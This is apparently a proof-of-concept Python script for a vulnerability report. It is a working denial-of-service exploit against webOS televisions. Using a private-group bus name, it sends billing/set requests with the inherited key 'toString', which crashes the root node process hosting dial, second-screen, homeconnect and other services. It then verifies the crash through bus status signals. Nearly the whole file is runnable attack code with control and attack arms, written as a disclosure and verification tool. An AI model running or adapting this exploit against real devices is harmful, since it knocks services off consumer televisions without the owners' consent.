#!/usr/bin/env python3
"""A "type" of "toString" in billing/set ends the root node process that hosts ten webOS services.

Run this on the television with /usr/bin/python3.10, as any user. If you run
it as root, all bus calls come from a forked child that first drops to
--uid/--gid (default 505, the uid of the web application runtime).

com.webos.service.billing/set looks up the caller's "type" string as a key
of a plain JavaScript object. The service does not check that the key is an
own property, so an inherited name such as "toString" resolves to a member of
Object.prototype. A "toString" request is not answered, and after two such
requests the process ends. The method is granted to the compat "private"
group, which every service name in com.webos.app.webapphost-* has.

On webOS, JavaScript services share one node process that runs as root.
That process also holds com.webos.service.dial,
com.webos.service.secondscreen.gateway, com.webos.service.homeconnect and
other names, so all of them go off the bus together.

The oracle is the hub itself. The child subscribes to the hub's
registerServerStatus signal for --watch (default: several co-hosted names)
and then runs two arms with the same timing:

  control  two set calls with a "type" that is not a key of the table
           (they get a structured error). No watched name may disconnect.
  attack   two set calls with "type": "toString". Watched names disconnect.

The child also checks that an ungranted control name is refused by the hub.
The host restarts on the next call to any of its names; at the end the
script calls billing/get once to start it again and reports the reply.
With --verify, run as root, the script also prints the pid and start time
of the process that holds com.webos.service.billing before and after each
arm (from /usr/sbin/ls-monitor --list).

PASS means: no watched name disconnected in the control arm, and in the
attack arm the watched names disconnected, including names other than
billing.
"""

import argparse
import json
import random
import subprocess
import sys
import time

BILLING = "com.webos.service.billing"
SET_URI = "luna://%s/set" % BILLING
STATUS_URIS = ("luna://com.webos.service.bus/signal/registerServerStatus",
               "luna://com.palm.bus/signal/registerServerStatus")
WATCH = (BILLING, "com.webos.service.dial", "com.webos.service.secondscreen.gateway",
         "com.webos.service.homeconnect", "com.webos.service.jsserver")

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. Run the script with /usr/bin/python3.10: the hub finds
# the role of the caller from /proc/<pid>/exe, and the shipped role of that
# interpreter is "type": "regular". The hub thus applies the normal
# access-control groups to each call.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=8):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it touches the bus. This clears all capabilities, so the
    child has the privileges of an ordinary app process. The result records
    the uid and CapEff of the child, so the output shows the drop.
    """
    import json
    import os

    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def one_call(uid, gid, name, uri, payload, timeout=8):
    """Register as name in a dropped child, send one call, return the reply."""
    return run_as(uid, gid, lambda: Bus(name).call(uri, payload, timeout))


def is_denied(reply):
    """Only the hub writes this text. Any other reply came from the service."""
    return HUB_DENIAL in (reply or "")


def compact(text):
    return "".join((text or "").split())


class Watcher(Bus):
    """A Bus that also keeps registerServerStatus subscriptions."""

    def __init__(self, name):
        Bus.__init__(self, name)
        ct = self.ct
        self.events = []
        self.t0 = time.time()
        sub_t = ct.CFUNCTYPE(ct.c_bool, ct.c_void_p, ct.c_void_p, ct.c_void_p)
        self._sub_cb = sub_t(self._on_event)

    def _on_event(self, _handle, message, _ctx):
        payload = (self.ls.LSMessageGetPayload(message) or b"").decode("utf-8", "replace")
        self.events.append((round(time.time() - self.t0, 2), payload))
        return True

    def watch(self, names):
        ct = self.ct
        for uri in STATUS_URIS:
            ok = True
            for name in names:
                token = ct.c_ulong(0)
                body = json.dumps({"serviceName": name}).encode()
                if not self.ls.LSCall(self.handle, uri.encode(), body, self._sub_cb, None,
                                      ct.byref(token), ct.byref(self.err)):
                    ok = False
                    break
            if ok:
                self.pump(2)
                if self.events and not any(HUB_DENIAL in p for _, p in self.events):
                    return uri
            self.events = []
        return None

    def pump(self, seconds):
        """Dispatch bus events for the given time without using the main loop."""
        end = time.time() + seconds
        while time.time() < end:
            while self.gl.g_main_context_iteration(None, 0):
                pass
            time.sleep(0.05)

    def state(self):
        """Last connected value per name, from the events so far."""
        out = {}
        for _, payload in self.events:
            try:
                data = json.loads(payload)
            except ValueError:
                continue
            if "serviceName" in data and "connected" in data:
                out[data["serviceName"]] = data["connected"]
        return out


def host_of(name):
    """pid and /proc start time of the process holding name (root only)."""
    try:
        text = subprocess.run(["/usr/sbin/ls-monitor", "--list"], capture_output=True,
                              text=True, timeout=10).stdout
    except (OSError, subprocess.SubprocessError) as exc:
        return "ls-monitor: %s" % exc
    for line in text.splitlines():
        cols = [c.strip() for c in line.split("\t")]
        if len(cols) > 1 and cols[1] == name:
            pid = cols[0]
            try:
                with open("/proc/%s/stat" % pid) as fh:
                    start = fh.read().rsplit(")", 1)[1].split()[19]
            except (OSError, IndexError):
                start = "?"
            return "pid=%s start=%s" % (pid, start)
    return "not on the bus"


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.app.webapphost-poc" + nonce,
                    help="service name with the private group (default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--watch", nargs="+", default=list(WATCH),
                    help="names to watch for disconnects (default: %(default)s)")
    ap.add_argument("--window", type=int, default=8,
                    help="seconds to watch after each arm (default 8)")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the calls when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the calls when run as root (default 505)")
    ap.add_argument("--verify", action="store_true",
                    help="as root: also print the host pid and start time around each arm")
    args = ap.parse_args()

    ctl = one_call(args.uid, args.gid, args.control_name, SET_URI,
                   json.dumps({"type": "poc" + nonce, "option": {}}))
    print("control uid=%s CapEff=%s name=%s" % (ctl.get("uid"), ctl.get("capeff"),
                                                args.control_name))
    print("        reply: %s" % ctl.get("result", ctl.get("error")))

    def arms():
        w = Watcher(args.name)
        out = {}
        # start the host, so that every watched name is on the bus
        out["wake"] = w.call(SET_URI, json.dumps({"type": "pocwake" + nonce, "option": {}}), 8)
        out["status_uri"] = w.watch(args.watch)
        out["initial"] = w.state()
        for arm, kind in (("control", "pocNoSuchType" + nonce), ("attack", "toString")):
            mark = len(w.events)
            t = round(time.time() - w.t0, 2)
            replies = [w.call(SET_URI, json.dumps({"type": kind, "option": {}}), 3)
                       for _ in range(2)]
            w.pump(args.window)
            out[arm] = {"t": t, "type": kind, "replies": replies, "events": w.events[mark:]}
            if arm == "control":
                # same starting state for the attack arm
                out["between"] = w.call(SET_URI, json.dumps({"type": "pocwake" + nonce,
                                                             "option": {}}), 8)
                w.pump(2)
        out["restart"] = w.call("luna://%s/get" % BILLING,
                                json.dumps({"type": "poc" + nonce}), 10)
        w.pump(3)
        out["final"] = w.state()
        return out

    if args.verify:
        print("verify  before: %s holds %s" % (host_of(BILLING), BILLING))
    res = run_as(args.uid, args.gid, arms)
    print("app     uid=%s CapEff=%s name=%s" % (res.get("uid"), res.get("capeff"), args.name))
    if "error" in res:
        print("ERROR: %s" % res["error"])
        return 1
    out = res["result"]
    print("wake reply   : %s" % compact(out["wake"]))
    print("status signal: %s" % out["status_uri"])
    print("initial      : %s" % json.dumps(out["initial"], sort_keys=True))

    def disconnected(events):
        names = set()
        for _, payload in events:
            try:
                data = json.loads(payload)
            except ValueError:
                continue
            if data.get("connected") is False and "serviceName" in data:
                names.add(data["serviceName"])
        return names

    lost = {}
    for arm in ("control", "attack"):
        a = out[arm]
        print("%-7s at t=%ss type=%s" % (arm, a["t"], a["type"]))
        for i, reply in enumerate(a["replies"]):
            print("   reply %d: %s" % (i + 1, compact(reply) if reply else "(none in 3s)"))
        for t, payload in a["events"]:
            print("   t=%-6s %s" % (t, compact(payload)))
        lost[arm] = disconnected(a["events"])
        print("   disconnected: %s" % (sorted(lost[arm]) or "none"))
    print("restart reply: %s" % compact(out["restart"]))
    print("final        : %s" % json.dumps(out["final"], sort_keys=True))
    if args.verify:
        print("verify  after : %s holds %s" % (host_of(BILLING), BILLING))

    if not is_denied(ctl.get("result")):
        print("INCONCLUSIVE: the control name was not refused by the hub.")
        return 2
    if not out["status_uri"]:
        print("INCONCLUSIVE: no registerServerStatus subscription was accepted.")
        return 2
    if lost["control"]:
        print("INCONCLUSIVE: names disconnected in the control arm too.")
        return 2
    others = lost["attack"] - {BILLING}
    if others:
        print("PASS: two billing/set calls with type \"toString\" from a private-group "
              "name took %d watched names off the bus (%s); the control arm took none."
              % (len(lost["attack"]), ", ".join(sorted(lost["attack"]))))
        return 0
    print("FAIL: no co-hosted name disconnected in the attack arm.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
